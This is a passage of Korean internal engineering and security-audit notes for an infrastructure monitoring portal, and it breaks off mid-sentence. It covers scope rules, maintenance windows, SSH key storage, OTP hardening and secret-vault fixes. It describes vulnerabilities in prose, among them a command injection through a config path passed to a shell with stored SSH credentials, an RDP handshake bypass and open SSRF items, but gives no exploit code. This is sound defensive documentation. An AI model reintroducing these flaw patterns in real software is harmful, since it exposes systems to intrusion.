    이제 **재확인(시한 연장)은 재확인 라우트 하나**다 — 고치기는 confirmedAt 을 바꾸지 않는다(만료된 창은 고쳐도 만료 그대로 · 합 규칙 후보도 저장될 confirmedAt 그대로) ·
    목록의 `canConfirm` 은 재확인 라우트와 **같은 판정**(`bmMaint.ownerNeed` — 창 하나 규칙 + 합 규칙 · 입력 = 이 노드의 창 + 신선한 배포본)이고 합 규칙에 막히면 `confirmOwner: 'combined'`(화면 한 줄 안내) ·
    ⚠ 3회차 재확인 R2(회귀 `bmUsageLoop3` R2): 합 규칙의 24시간 창 시작 후보에 **후보 발생마다 (시작 − 24시간 + 1ms) · (끝 − 1ms)** 를 더했다 — 합친 구간 끝점만 보던 예전 판은 소유자 창으로 상시 덮인 서버에서
    운영자의 ‘수요일 00:00 12h’ · ‘수요일 12:00 12h’ 를 200 으로 통과시켰다(지금 403 · 정확 경로와 빠른 경로가 같은 `windowOver`). R1: 목록 · 쓰기의 합 규칙은 `ownerNeed`(async · 단계 사이 양보 · 목록은 한 요청 메모)로 같은 판정 그대로.
    `approvedBy` 는 **기록일 뿐 합 판정에 쓰지 않는다** — 운영자 혼자 12h 창 두 개 + 재확인, 또는 소유자 12h 창 옆에 12h 를 붙여 ② 보류를 상시 · 무기한으로 만들던 경로 차단 ·
    소유자가 운영자 창 이름만 고쳐 approvedBy 가 붙어도 합에서 빠지지 않는다). **rev 없는 고치기 · 끝내기 · 재확인 · 지우기는 409 rev-required**(마지막 쓰기 승리 금지).
  - 동시 쓰기: 저장소 직렬 큐 + 창마다 rev(없거나 다르면 409) · 손상이면 503 · 쓰기 거부. 감사 `bm-perf.maintenance`(op create/edit/end/confirm/delete · 대상 종류 · 법인 · 수 · 일정 꼴 · 범위 · 사유 앞 120자) · `bm-perf.capacity.recompute`.
  - 다시 계산(`POST /capacity/recompute`)은 operator 이상 + **전체 범위만**(전 법인 대상 계산을 범위 계정이 일으키지 않게).
  - 배포 인출 `GET /api/central/bm-maint` 은 **개별 토큰으로 인증된 이름에만**(공유 토큰 `?agent=` 는 distribute:false — 남의 법인 정비 일정을 받아 가거나 억제를 씌울 수 없다) · 창 파일 손상이면 지속 503.
- ⚠⚠ **리눅스 성능 8b단계 API(`routes/api/{bmTop,bmIdle,bmPower}.js`) — 범위 먼저 · 사용자 이름은 관리자 판본만 · 인자 · 환경은 아예 읽지 않는다**
  - 프로세스 Top-N(`/tools/bm-usage/perf/:key/top` · `/top/band`): 해석은 `resolvePerfTarget` 하나(범위 밖 · 귀속 없음 · 없는 키 404 · 비관리자는 가림 토큰으로도 찾는다) · ts · 창 형식 밖 400 ·
    **프로세스 사용자 이름은 관리자 판본(`isAdminReq` = `isAdminDetailUser`)에만 원문** — 그 밖은 `maskedIdToken`(같은 값은 같은 토큰). 근거: OS 계정 이름은 7a 로그 분석의 계정과 같은 등급(어떤 계정이 서버에 있고 무엇을 돌리나).
    comm 은 기능의 본문이라 가리지 않되 주소 꼴(등록부 · IPv4)은 가린다 · 인자 · 환경 · 열린 파일은 **수집 명령이 읽지 않는다**(명령 문자열 스윕 시험) · kill 등 조작 경로 없음.
  - 저활용(`/tools/bm-usage/idle`): 행 법인으로 범위 거르기(귀속 없음은 범위 계정에 숨김) · 출처(노드) 목록도 보이는 행의 노드만 · 검토한 사람은 비관리자에게 가림 토큰 ·
    검토 쓰기(`POST …/idle/review`) = 운영자 이상 · **조회 밖 404 → 쓰기 밖 403**(`resolvePerfTarget` → `inUserWriteScope`) · 상태 열거 밖 400 · ‘유지’ 사유 필수 · 저장은 운영 주석(auto `idle:<상태>`) · 감사 `bm-perf.idle.review` ·
    다시 계산(`…/idle/recompute`)은 전체 범위만(403 full-scope-only) · 감사.
  - 전력 · 온도(`/tools/bm-usage/power`): **범위로 서버 기록을 먼저 거른 뒤 합한다**(범위 밖 서버가 합 · 랙 · 피크에 섞이지 않게) · 랙 배치도 보이는 법인 것만 · ⚠ 집계 함수의 `cfg` 에 설정 원본(`power.racks` — 전 법인 랙 · 서버 키)을 넘기지 말 것(시험이 잡은 누수 — 응답 cfg 로 범위 밖 랙이 샜다) ·
    알림 규칙 GET 의 `power.racks` · `racksText` 도 보이는 법인 것만 · 랙 배치 쓰기는 알림 규칙 PUT(설정 소유자 등급) — 텍스트는 서버가 해석(`perfRules.parseRackText` — 같은 랙 두 번 · 한 서버 두 랙 · 상한 범위 = 400).
  - 반증 F7: 비관리자 판본은 프로파일 단서(hint)도 **가린 사용자로 다시 계산**(`maskTopRows` — ‘gpdb’ 는 계정 gpadmin 에서 나온 단서라 두면 가림 토큰 ↔ gpadmin 대응이 샌다 · 같은 값 = 같은 토큰이라 다른 서버 행까지 풀린다).
  - 반증 F9: 저활용 검토 쓰기 대상 = **(법인, 키) 쌍** — 요청에 `vcenterId` 필수(없으면 400) · `resolvePerfTarget(…, { vcenterId })` 가 그 법인 대상만 찾는다(키 충돌 때 다른 법인 서버에 적히던 결함 · 자기 법인 운영자 404). 조회 밖 404 → 쓰기 밖 403 순서는 그대로.
  - ~~**다음 점검 첫 후보(8b 이전부터의 별건 — 고치지 않음)**~~ → ✅ **고쳤다(다음 점검 ① · 2026-11-08)**. ⚠ **정정**: 위 옛 줄의 ‘범위 밖 노출은 아니다(범위 거르기가 먼저)’ 는
    **틀렸다** — 범위 거르기는 첫 대상을 고른 **뒤**였다. 기준판(b533c396) 재현: ⓐ 관리자는 `?vcenterId=` 를 줘도 늘 이 노드 서버(엣지 B · C 의 같은 키 서버를 볼 길이 없었다)
    ⓑ 범위 운영자 B · C 는 자기 서버가 **404**(첫 대상 A 가 범위 밖) ⓒ 엣지끼리만 겹치는 키도 첫 엣지에서 멈춰 C 범위 계정 404 · 주석 쓰기는 관리자 요청이 이 노드 서버에 적혔다.
    노출은 아니었지만 **잘못된 서버(ⓐ)와 자기 서버 거부(ⓑ ⓒ)** 였다. 이제:
    · 해석은 `routes/api/bmUsage.js resolvePerfTarget` **하나**(bmPerfView · bmTrendView · `/history` 가 따로 두던 사본을 없앴다) — 후보 = 이 노드 + 엣지 보관분 **전부**의 같은 키(비관리자 가림 토큰 포함 ·
      토큰은 대상 목록마다 한 번 만든 색인) → `vcenterId` 를 주면 그 법인만 → **범위 밖 · 귀속 없음은 세기 전에 뺀다** → 같은 쌍(`maint/judge.js targetIdOf`)은 하나(이 노드 > 엣지 — 엣지끼리는 최근 보관분) →
      0 = 404(범위 밖만 있어도 같은 모양) · 1 = 그 서버 · 2+ = **400 `ambiguous-key` + `candidates`(범위 안 법인만 — `{vcenterId, vcName}`)**. 응답 모양은 `perfTargetFail` 하나.
    · 요청의 법인은 `perfVcOf(req)`(본문 → 질의 `vcenterId`) · 여러 대(비교 · 주석)는 `perfPairsOf(keys, vcenterIds)`(같은 순서). 정비 창 쓰기(8a)의 `corpOnly`/`corpsOfKey` 사본도 이 함수로 바꿨다(400 계약 그대로).
    · 운영 주석 **읽기**도 쌍(`annotForPair` — 키 ∧ 법인 ∈ 주석 법인 집합 · 여러 법인 · 여러 서버 주석은 짝을 저장하지 않아 근사 — 정직 기록) · 비교 표의 열 식별은 요청 쌍 `cid`(같은 키 두 열이 표에서 섞이지 않게).
    · 회귀 `server/test/bmPerfKeyPair.test.js`(실제 api 라우터 — 상세 · 추이 · 장치 · 로그 · Top-N · 튜닝 · 용도 · 용량 · 플레이북 · 목표선 · 변경 × 관리자 · 범위 관리자 · 범위 운영자 · 주석 · 검토 · 정비 창 · 집중 ·
      스냅샷 · 포트 매핑 · 용도 태그 쓰기 · 소스 스윕(호출마다 `vcenterId` + `perfTargetFail`) · 비용 실측) · 변이 23건 전부 잡힘.
    · **저장 단계** — ⚠ **정정(2차 반증 F1)**: 첫 판은 ‘같은 노드 같은 키 두 서버는 값이 섞인다(사실) → 둘 다 수집하지 않는다’ 고 적었지만, 실제 파이프라인에서는
      분류(`insights/fleetInventory.js classifyFleet` — 같은 dk 의 둘째 서버) · 서버 목록 단계(`buildServerUniverse` — 공통 태그 · 호스트명이 겹친 전력 미보고 등록부 서버) ·
      가상화 호스트 루프(`targets.js` — 같은 키 대상이 있으면 건너뜀)가 **둘째 서버를 조용히 버려** key-conflict 경로에 닿지 않는다. 섞임은 기본키가 허용하는 상태이지 파이프라인 사실이 아니었고,
      실제 결함은 **조용한 제외**(그 서버가 대상에도 ‘대상이 아닌 서버’ 에도 없음)였다. key-conflict 는 방어 코드로 남는다.
      → 사용자 결정(2026-11-08): 버려지던 서버를 **‘식별 키가 겹치는 서버’** 로 보이고 사용자가 정한다(`GET/POST/DELETE /tools/bm-usage/key-overlaps[/decision]` — `routes/api/bmKeyOverlaps.js`):
      읽기 = tools + 조회 범위(범위 밖 법인 행 없음 · **겹친 상대가 범위 밖이면 이름도 개수도 싣지 않음** · 주소(iDRAC · OS)는 관리자 판본만 · 결정한 사람은 관리자만) ·
      쓰기 = operator 이상 + **조회 밖 404 → 쓰기 밖 403**(되돌리기도 — 겹침이 풀린 서버는 결정 기록의 법인으로) · ‘수집에 추가’ 는 별도 키 `<법인>:<serverId>`(지금 대상 키와 겹치면 409) ·
      결정 파일 `bm-key-decisions.json`(원자 쓰기 0600 · 직렬 큐 · 손상 보존 → 읽기 503 · 쓰기 거부 · **못 읽으면 결정을 하나도 적용하지 않고** 사유를 sourceErrors 로) · 감사 `bm-usage.key-decision`.
      이미 수집 중인 서버(겹친 쌍 중 남은 쪽)의 키 · 이력은 그대로다. 엣지가 맡는 법인 서버의 결정은 그 엣지의 같은 화면(파일은 노드마다) — 중앙 → 엣지 배포는 다음 점검 후보.
    · **용도 태그 저장(2차 반증 F2 — 범위 경계 위반)**: 첫 판은 해석만 쌍이고 저장은 키 단독이라, 범위 관리자 A 가 단 태그가 같은 키의 **쓰기 범위 밖 법인 B 서버** 판정을 바꾸고 B 의 해제가 A 를 지웠으며
      B 관리자에게 A 관리자 계정명이 보였다(재현). → 저장 · 조회 키 규칙은 `bmusage/purposeKey.js` 하나: 읽기는 늘 `<법인>|<키>` 쌍 → 기본 열쇠(서비스태그 키면 그 태그 · 아니면 키) ·
      쓰기는 쌍 키 — 서비스태그 키는 **전역 열쇠로 써도 될 때만** 그 태그(판정기 `bmusage/commonTag.js` 하나: 공통 기본값(‘To Be Filled By O.E.M.’ 목록 · 4자 미만 · 반복 · 연속 숫자) 아님 ·
      이 노드 + 엣지 보관분에서 둘 이상 법인에 없음 · 이 노드 겹침 목록에 없음 · **이 노드가 같은 저장소를 쓰는 서버를 다 앎**(엣지 · 단일 노드 — 중앙이 엣지에 맡기면 모름) — 2차 재확인 G1:
      첫 판은 ‘서비스태그는 전역 유일’ 이라 보고 태그 단독으로 썼는데 공통 태그에서 F2 가 그대로 성립했다. 전역 태그로 쓸 때는 그 서버의 쌍 행을 지운다(쌍 먼저 읽기라 남으면 새 값을 가린다)) ·
      예전(키 단독) 행: **범위 계정은 지우지 않는다**(쌍 행만 쓰고 `legacyRemains` 로 남았다고 말한다 — 2차 재확인 G2: 첫 판은 ‘지금 보이는 대상’ 이 모두 쓰기 범위 안이면 나눠 옮기고 지웠는데,
      엣지 보관분은 중앙이 조회할 때만 당기는 메모리라 재시작 뒤 · 첫 당김 전 · 엣지의 대상이 아닌 서버를 세지 못해 다른 법인 서버의 태그가 사라졌다 — 409 legacy-shared 는 없앴다) ·
      전체 범위 계정은 판정기가 complete 일 때만 그 열쇠의 서버(대상 · **대상이 아닌 서버**)마다 쌍으로 나눠 옮기고 지운다(값 · 처음 단 사람 보존) ·
      예전 행에서 온 태그의 계정명은 범위 계정에 싣지 않는다. 7b 일괄 등록의 용도 · 역할도 같은 규칙(공통 태그 · 같은 태그 서버 여럿이면 적용하지 않음 `purpose-common-tag` · 저장 키는 분석이 정한 것 — `purposeKey.tagTargetsOf` 하나를
      중앙 라우트와 **엣지 배포 적용**(`onboard/edgeApply.js` — 3차 재확인 H1: 예전에는 문맥에 tagTarget 이 없어 공통 태그도 전역 열쇠로 썼다)이 같이 쓴다 · 엣지의 아직 대상이 아닌 새 서버는
      판정기가 전역 열쇠로 써도 된다고 하고 그 배포에 태그 행이 하나일 때만 · 대상을 못 읽으면 적용하지 않음). 공통 기본값 판정은 NFKC · 0폭 문자 제거 뒤 영숫자 꼴로도 비교한다. 목표선의 서버별 목표(`bm-perf-slo.json servers`)도 키 단독이지만 쓰기가 설정 소유자 등급(전체 범위)만이라 범위 위반은 없다(남은 것 — 같은 키 두 법인 서버가 목표를 같이 쓴다).
    · **OS 계정 등록 고르기(2차 재확인 G3)**: 예전에는 iDRAC 주소 → 이름 → 이름 = 주소 순으로 **첫 등록**을 집어 법인을 보지 않아, ‘수집에 추가’ 한 공통 태그 서버(같은 이름 ‘db01’ 이 두 법인)가
      **다른 법인 등록의 주소 · 계정으로 SSH** 했다(재현 rvn1/v2/r9). → `targets.js pickOsEntry` 하나: 단계마다 다른 법인으로 지정된 등록은 쓰지 않고(`os-foreign`) · 이 법인 등록 우선 ·
      별도 키 서버(strict)는 법인이 맞는 등록만(법인 미지정이면 `os-ambiguous`) · 남은 등록의 주소가 여럿이면 `os-ambiguous`(어느 장비인지 모름 — 0/정상 아님). 일반 대상은 법인 미지정 ·
      주소 하나인 등록(7b 이전 현장 대부분)은 예전과 같은 등록을 고른다(시험 bmKeyOverlap ⑫ A/B 3,200 사례 동일) — 달라지는 것은 다른 법인 지정 등록 · 같은 이름 다른 주소 · 지정/미지정 혼재뿐이고,
      그 서버는 OS 경로 없이 사유(`missing` · 대상이 아닌 서버 · 겹침 행 `osIssue`)가 화면에 보인다. 3차 재확인 H2: iDRAC 도 없어 대상이 아닌 서버가 되면 사유를 OS 쪽(`os-foreign` ·
      `os-ambiguous`)으로 싣고 iDRAC 사유는 `idracIssue` 로 함께(예전: `no-idrac` 하나 — 기준판에서 OS 로 수집되던 서버가 왜 빠졌는지 말하지 못했다) · 귀속 없음 대상에게 법인 지정 등록은 `os-ambiguous`.
    · 반증 F3: 범위 계정의 `counts.keyConflicts` 는 보이는 줄의 고유 키 수 · 줄의 `peers`(범위 밖 서버까지 센 수)는 싣지 않는다. 반증 F4: 귀속 없음 후보는 **노드까지** 가른다
      (쌍 = `|키@노드` · 고르는 값 `-@<노드>` · 후보에 `pick` · `via`(이 노드도 agent 이름이 있어 단추가 ‘엣지 <이 노드>’ 로 보였다 — 2차 재확인 G4) — 사유 수 = 후보 수 = 버튼 수 · 범위 계정은 귀속 없음을 못 본다). 반증 F5: 시험 ⑤ 소스 스윕은 첫 인자 이름과 무관하게 호출을 세고
      `vcenterId` 값이 요청에서 온 식인지 · 대상 목록을 읽는 함수 안 키 비교 선택 · 키 맵이 허용 목록에 있는지 본다(반증 변형 5종이 걸린다 — 시험이 고정).

- **(server/CLAUDE.md 에서 옮김) 7b · 8a · 8b — 서버 불변조건 요약 원문**(2026-11-27 보안 잔여 11-27 — server/CLAUDE.md 크기 상한 40,000B 에 닿아 그 자리에는 한 줄 포인터만 남겼다.
  아래 네 단락은 옮기기 전 문구 그대로이고 '되돌리지 말 것' 은 그대로 유효하다. 상세는 이 파일의 7b · 8a · 8b 항목과 `idrac-server.md` · `edge.md` · `perf-db.md`):
  - **7b SSH 키 저장소(`bmusage/onboard/keyStore.js` · `ssh-keys.json`)**: 관리 = 소유자 등급 + 본인 OTP(`reauth` 는 마지막 게이트) · 응답 · 감사 · 백업 · 엣지 push 에는 지문 · 공개키만
    (번들 가림 `keyBundle.js` — 봉인본도 싣지 않음) · 손상이면 쓰기 거절(로드 먼저) · 주소가 바뀌면 `keyRef` · `credRef` 승계 없음 · 키가 없으면 비밀번호로 넘어가지 않음 ·
    키 서버는 엣지 위임 잡에 싣지 않음 · **저장 비밀을 주소에 묶는 쓰기(CSV · bm-storage keyRef/credRef · iDRAC 사본 · 엣지 배포)도 소유자 등급 + OTP**(r2) ·
    복호 실패 중 쓰기 거절 · 퇴역 키 접속 거부. **묶음 판정은 `bmusage/onboard/bindRule.js` 하나 · 등록부 `applyServerInput` 이 choke point** — `bindApproved === true` 는
    게이트를 통과한 호출만 세운다(bm-storage 라우트 OTP 뒤 · 온보딩 `plan.binds` · 엣지는 행의 중앙 승인 `bindOk`) · 새 쓰기 경로도 이 함수를 지나게(r3 R-N1). **키 배치(폴더 · 허용 기능)는 쓰기 때도 접속 때와 같은 판정**(`onboard/placement.js keyPlacementIssue` — 분석 · bmBindCheck · 회전: 폴더 밖 거부 · 기능은 경고 — 4회차 D1). 상세 `docs/rules/security-api.md` 7b 항목 ⑨ ⑩ ⑪.
  - **8a 정비 창(`bmusage/maint/*` · `routes/api/bmMaint.js`)**: 억제를 **늘리는** 쓰기(법인 · 태그 · 12h 초과 창 만들기 · 고치기 전/후 · 재확인)는 소유자 등급(`isOwnerTier`), 줄이는 쓰기(지금 끝내기 · 지우기)는 쓰기 범위 ·
    판정은 `maint/judge.js` 하나(서버 · 엣지 · 화면) · **억제에는 시한**(발생 끝 · 길이 상한을 계산에서도 · 반복 92일 재확인 · 엣지 배포본 24h) · 못 읽은 창 파일은 억제가 아니다 ·
    인증 거부(authGuard)는 창과 무관 · 배포 인출은 개별 토큰만 · 엣지는 같은 `normalizeWindow` 로 다시 자른다. **서버 대상 = (법인, 키) 쌍**(판정 · 배포 · 쓰기 — IP 키는 법인끼리 겹친다) ·
    12h 소유자 규칙은 **같은 서버를 덮는 창 전부(소유자 · 법인 · 태그 창 포함)의 합**(`store.coverNeedsOwner` · 재확인 포함 · approvedBy 는 기록만) · rev 없는 쓰기 409 · 해제 알림은 억제하지 않는다 · **재확인은 재확인 라우트 하나**(고치기는 confirmedAt 을 바꾸지 않는다 — 점검 반복 3회차) · 엣지 배포 history 창은 지난 구간 제외용이라 **지금 판정(억제)에서 뺀다**. 상세 `docs/rules/{idrac-server,security-api,edge}.md` 8a 항목.
  - **SSH exec 안 timeout 합 + 여유 ≤ 그 exec 시한**(8b 반증 F1 — 4 · 5단계부터의 결함): 주 명령은 exec 하나라 넘치면 그 주기 전 구획을 잃는다 — 새 구획 · exec 는 `test/bmTop8bBudget.test.js` 기계 산수를 지킨다(needs-restarting ↔ dnf 한 주기 하나).
  - **8b Top-N · 저활용 · 전력(`bmusage/{parse/linuxTop,topStore,idle,powerAgg}.js` · `routes/api/{bmTop,bmIdle,bmPower}.js`)**: Top-N 은 **같은 세션 별도 exec**(주 명령 밖 · 실패 격리) · **comm 만**(인자 · 환경 · 열린 파일 · kill 없음 —
    top COMMAND 열은 셸 밖으로 내지 않는다) · 줄마다 고정 접두 · awk getline 으로 /proc 을 읽지 않는다(mawk 중단) · 권한 없는 I/O = null · 프로세스 사용자 이름은 관리자 판본만 원문 ·
    전력 · 저활용은 **범위로 서버를 먼저 거른 뒤** 합한다 · 집계 cfg 에 설정 원본(전 법인 랙)을 넘기지 않는다 · 검토 쓰기 = (법인, 키) 쌍 · 404 → 403 · 비관리자는 계정 단서(gpdb)도 숨김 ·
    저활용 활동은 포탈 수집 로그인 제외 · 랙 여유는 다 측정된 랙만 · 상세 `docs/rules/{idrac-server,security-api,edge,perf-db}.md` 8b 항목.

- **(v2.976) 집중 모니터링 API · 수집**(`routes/api/focusMon.js` · `server/src/focusmon/CLAUDE.md`):
  - 조회는 `requireRole('admin')` + `fullScopeOnly`(전 법인 서버 주소 · 프로세스가 나온다 — 대상이 vCenter 귀속이 아니라 범위 계정에 나눌 축이 없다) · 쓰기는 전체 쓰기 범위 · 데모 계정 쓰기 차단 · CSV 는 `data.csv` 권한.
  - 등록부에 비밀 없음(IP · 포트 · 계정 · 담당 노드). 접속은 노드가 만든 키(`util/sshKeyStore.js` — 아이실론 키와 같은 공장)만 · 응답에는 공개키 · 지문만.
  - 인증 거부는 `util/authGuard.js` 로 멈추고 사람이 ‘다시 연결’ 할 때 한 번 시도(60초에 한 번) · 대상 주소는 엄격한 IPv4 + SSRF 정적 가드 · 등록부를 못 읽으면 503.
  - 원격 명령은 미리 만든 상수(주기별) · 프로세스는 comm 만(cmdline · environ 0) · 프로세스 사용자 이름은 `isAdminDetailUser` 만 원문.

- **전체 점검 19회차 — 인증 · 세션 · 로그인**(`test/securityFullAudit19.test.js` · 2026-11-15):
  - **A-1 진행 중 인증 묶음**(`routes/auth.js`): 잠금은 인증 전 · 실패는 인증 뒤에 세므로 AD bind 를 기다리는 동안 같은 계정 · 출발지 동시 요청이 모두 DC 까지 갔다
    (재현: 동시 200 → bind 200회). 진행 중 인증 **계정당 1 · 출발지당 8** — 넘치면 429(실패로 세지 않음). 로컬 인증은 동기라 걸리지 않는다.
  - **A-2 본인 OTP 재등록**: 이미 등록된 계정은 begin 에 `currentCode`(verifyUserOtp — 1회용 · 잠금, 빈 값은 실패로 안 셈) → 10분 안 confirm. 등록 전 세션(처음 등록)은 그대로.
    폰 분실 복구는 관리자 대리 등록(`/admin/users/:u/totp/*`) · `otp-enroll.sh`. 웹 본인 경로 화면(ForceOtpEnroll)은 처음 등록 전용이라 바뀌지 않는다.
  - **A-3 권한 파일 fail-closed**(`auth/permissions.js`): 손상 · 읽기 오류 · 재시작 뒤 보존본만 → operator · viewer 대시보드만 · 재정의 없음 · admin 끌 수 있는 키 끔(super_admin 은 늘 허용).
    서비스 점검 목록 + 권한 화면 저장 또는 '기본값으로 확정' 으로 풀림. **security-session.json 손상(약해짐)은 사용자 결정 대기** — 강한 쪽(otp_only 등)으로 닫으면
    전원 OTP 강제 등록이 되어 운영 영향이 크다(audits.md 19회차).
  - **A-4 users.json 읽기 오류 fail-closed**(`auth/auth.js loadUsers`): 원본 유지 · 계정 생성 금지 · `persistUsers` 거절 · 초기 비밀번호 안내 금지 · `usersReadError()`.
    형태가 다른 파일(users 배열 아님 · 빈 목록)은 시드 전에 보존한다.
  - **A-5** 로그인 성공은 그 계정의 실패 수만큼만 출발지 카운터에서 뺀다(자기 계정 성공을 끼워 출발지 한도를 비우던 것) · **A-11** RDP 티켓은 발급자만 소비(다른 사람 시도는 티켓을 지우지 않음) ·
    **A-12** `addressMask` IPv6 리터럴 정규식은 길이(64) 먼저.
  - **남긴 것(결정 · 설계 필요)**: A-6 AD 세션 sub 정규화(kim · KIM · UPN · DOMAIN\kim 이 다른 세션 — 단일 세션 우회) · A-7 AD URL SSRF(ldap 스킴 · ULA 내부 DC 를 막지 않는 규칙 필요) ·
    A-8 로그인 성공 상한 · 폐기 기록 상한 넘침 처리 · A-9 소유자 목록의 로컬 계정 없는 이름을 같은 이름 AD 세션이 차지 · A-10 AD 켜짐 시 로컬 이름 응답 시간 차.
  - **20회차 반증(`securityFullAudit20`)**: F1 관리자 라우트 자기 대상(`/admin/users/:me/totp/*` · `password` POST/DELETE)도 현재 OTP(10분 안 확인은 재사용 —
    임시 비밀번호 재시도 때 같은 코드 재사용 방지에 걸리지 않게) · 화면 `UserAdmin.jsx withCurrentOtp` 가 코드를 받아 한 번 다시 보낸다 ·
    F2 등록 강제가 아닌 미등록 세션의 본인 OTP 등록 거부(대리 등록만) · F3 읽기 오류 중 `localNameTaken` 은 늘 참(AD 금지) · F9 계정 생성 · 중앙 배포 적용 거부 ·
    F4 `settingsLoadError.readError` — 읽기 오류는 '옮겼습니다' 라 하지 않고 확정 불가 · F5 권한 파일 오류 중 부분 저장(역할 행 · 사용자 재정의) 거절(초기화는 손상일 때만) ·
    F6 진행 중 묶음 키는 도메인 앞뒤를 뗀 이름 · F7 로그인 429 는 서버 문구(프록시 뒤 TRUST_PROXY 없으면 동시 AD 로그인 8건 상한) ·
    F8 확정 게이트: 베어메탈 SLO · 알림 규칙 · 튜닝 = 설정 소유자 · 아이실론 설정 = super_admin.

- **전체 점검 21회차 — 자격증명 · 비밀 보관(`securityFullAudit21`)**:
  - **M-1 키 없음 · 복호 실패 저장**(`security/secretVault.js`): 봉인된 값이 있으면 **키를 새로 만들지 않는다**(SECRETS_KEY_MISSING — 키 파일 읽기 오류도 같다, 임시 메모리 키 금지).
    복호에 실패한 비밀 칸의 원래 암호문은 문맥(경로 + 접속 식별 필드 — 표시 이름 제외)별로 기억해 다음 저장에서 '' 대신 그대로 쓴다 — env 를 되돌리면 복호된다.
    접속처(host · username · url)가 바뀐 항목은 되돌리지 않는다(secretCarry 규약).
  - **M-2 복호 오라클**: `openSecretsDeep` 는 비밀 칸(SECRET_FIELDS · extraFields)만 연다 — 이름 · 메모 칸에 넣은 남의 암호문을 목록이 평문으로 보여 주던 것.
    **남긴 것**: 비밀 칸 → 비밀 칸 이식(같은 노드 키 암호문 + 그 칸 쓰기 권한 — 문맥을 묶는 enc$2$ 형식이 필요).
  - **L-1 · L-3** 계정 · 게스트 조사 저장은 쓰기가 성공한 뒤에만 메모리를 바꾼다 · **L-2** 게스트 조사 계정 · vCenter 가 바뀌면 비밀번호 승계 안 함 ·
    **L-4 · L-8** 평문 점검 프리뷰(따옴표 값 통째로 · 따옴표 없는 값 줄 끝까지 · 매치 위치 숫자 붙던 것 · 줄 4KB · 반복 상한) · **L-5** 파싱 오류는 safeLoadText 요약 ·
    **L-6** SSH 개인키 KDF 반복(rounds) 상한 128 — parseKey(동기 bcrypt) 전에 `util/sshKeyKdf.js` · **L-7** 자가진단 완화 스위치 3개 추가 · 레벨 1 알고리즘 표기.
  - **남긴 것(낮음)**: L-9 peerTrust 상한 정리가 관찰 지문을 밀어냄(2만 항목 — 현재 규모 도달 어려움) · 통합 계정 연결 테스트 재인증 · '*' 계정 경고(설계 권고).
  - **22회차 반증(21 · 20회차 수정)**: M-1 의 '복호 실패 암호문 되돌리기' 는 엉뚱한 항목에 옛 비밀을 붙였다(위치 문맥 · 파일 이름 없음 · 접속처 변경 · 사람이 지운 칸 · 쉼표 이름) —
    **키를 쓸 수 없는 동안 비밀 파일 저장을 거절**(어느 모드든 · `secretsKeyMissing()`)로 바꿨다. 키를 정말 잃었으면 `SECRETS_KEY_LOST=true` 로 재시작(새 키 · 옛 암호문은 저장 때 지워짐) ·
    봉인 흔적은 JSON 문자열 값 모양으로만(이름 속 'enc$1$' 글자 오판 — D-9). 본인 OTP 판정은 경로 인자 앞뒤 공백을 지운 이름(D-1) · 확인 기억은 **계정 · 세션 · 동작** 단위 + 성공하면 소비(D-10) ·
    권한 파일 손상은 GET `/admin/permissions` 의 `loadError` 와 화면 표지 · 복구 안내 정정(D-11) · 저장 함수가 던지는 사유를 라우트가 그대로(D-12).

- **RDP 게이트웨이는 guacd 핸드셰이크(ready) 전 브라우저 프레임을 버린다**(전체 점검 48회차 F1 — `proxy/guacdTunnel.js`): 그 전 프레임을 guacd 로 쓰면 브라우저가 첫 `select` · `connect` 를 바꿔
  매핑 대상 · 범위 · 프로토콜을 건너뛴다. 세션 연장(`dvc-token`)만 서버가 소비한다. 쿼리의 화면 크기는 `rdpDim`(정수 · 범위로 자름).
  Guacamole 명령 파서의 길이 칸은 **숫자 1~10자리만**(49회차 F49-1 — 음수 길이로 무한 루프 · 이벤트 루프 정지). 동기 무한 루프 회귀 시험은 자식 프로세스 + 시한으로. 회귀 `test/rvH_remoteSession.test.js` 48회차 · `fullAudit48`.
- **guacd 연결 방식은 프록시 설정 `guacd.tls` · `guacd.verifyRdpCert`**(48회차 F2 사용자 결정 — 2026-11-17 '권장 사항으로 진행' · `proxy/guacdFlags.js` 판정 · `guacdTransport.js` 소켓):
  `tls` 면 포탈 → guacd 를 TLS 로 열고 **인증서 검증을 끄지 않는다**(WAN_TLS_INSECURE 와 무관 — connect 명령에 RDP 비밀번호가 실린다 · 사설 CA 는 WAN_TLS_CA_FILE) · 첫 `select` 는 `secureConnect` 뒤 ·
  `verifyRdpCert` 면 `ignore-cert=false`. 기본은 둘 다 꺼짐(예전 동작 — 켜면 기존 환경이 붙지 않을 수 있다). guacd 가 루프백이 아닌데 TLS 가 꺼져 있으면 설정 화면이 경고한다
  (웹 `proxyGuacdText.js` — 서버와 같은 판정 · `leftoverA56` 이 대조). 불리언 칸은 true/'true' 만 켬. 회귀 `rvH_remoteSession` '48회차 F2'(변이 4/4).
- **경로 기반 skip · 게이트는 소문자로 판정**(48회차 F3 — 전역 레이트리밋): express 라우팅은 대소문자를 가리지 않는다(v2.506 toolGate 와 같은 갈래).
- **셸 명령에 보간되는 요청 값은 저장 · 시험 · 실행이 같은 화이트리스트 판정 하나를 쓴다**(전체 점검 157회차 B5 — 재현): `POST /remote/deploy/test` 가 요청의 `haproxyConfigPath` 를
  저장된 SSH 비밀번호 · 개인키로 도는 `test -r <경로>` 에 그대로 넣어, 설정을 바꿀 수 없는 범위 관리자가 중계 서버에서 임의 명령을 돌리고 출력을 받았다. 판정은 `proxy/registry.js haproxyCfgPathIssue`
  (절대 경로 · 영숫자와 . _ - / · 255자) 하나 — 저장(`deployTargetIssue`) · 시험 · 배포(`proxy/deploy.js`)가 같이 부른다. '저장할 때만 검사' 는 시험 라우트처럼 **저장을 거치지 않는 값**을 놓친다.
  새 원격 실행 경로를 만들면 '요청 값이 저장된 자격증명과 함께 셸에 닿는 길' 을 먼저 그린다. 회귀 `server/test/full157.test.js`.
- **중계 서버 SSH 자동 배포의 검증 · 재적재 명령은 값을 정한 주체로 신뢰를 나눈다**(보안 잔여 11-27 M1 — 2026-11-08 감사 C-1 · 157회차가 경로만 막고 남긴 것 · 판정 코어 `proxy/registry.js resolveDeployCmd` 하나 ·
  회귀 `server/test/secResidual1127Proxy.test.js` 16건 · 웹 `proxyDeployCmd1127` · 변이 54/54 + 20/20):
  - portal.env `PROXY_VALIDATE_CMD` · `PROXY_RELOAD_CMD`(root 소유 — 호스트 운영자 값)는 문법 검사 없이 그대로 실행하고 **호출 시각에** 읽는다(`operatorDeployCmd` — 모듈 로드 때 굳히지 않는다 ·
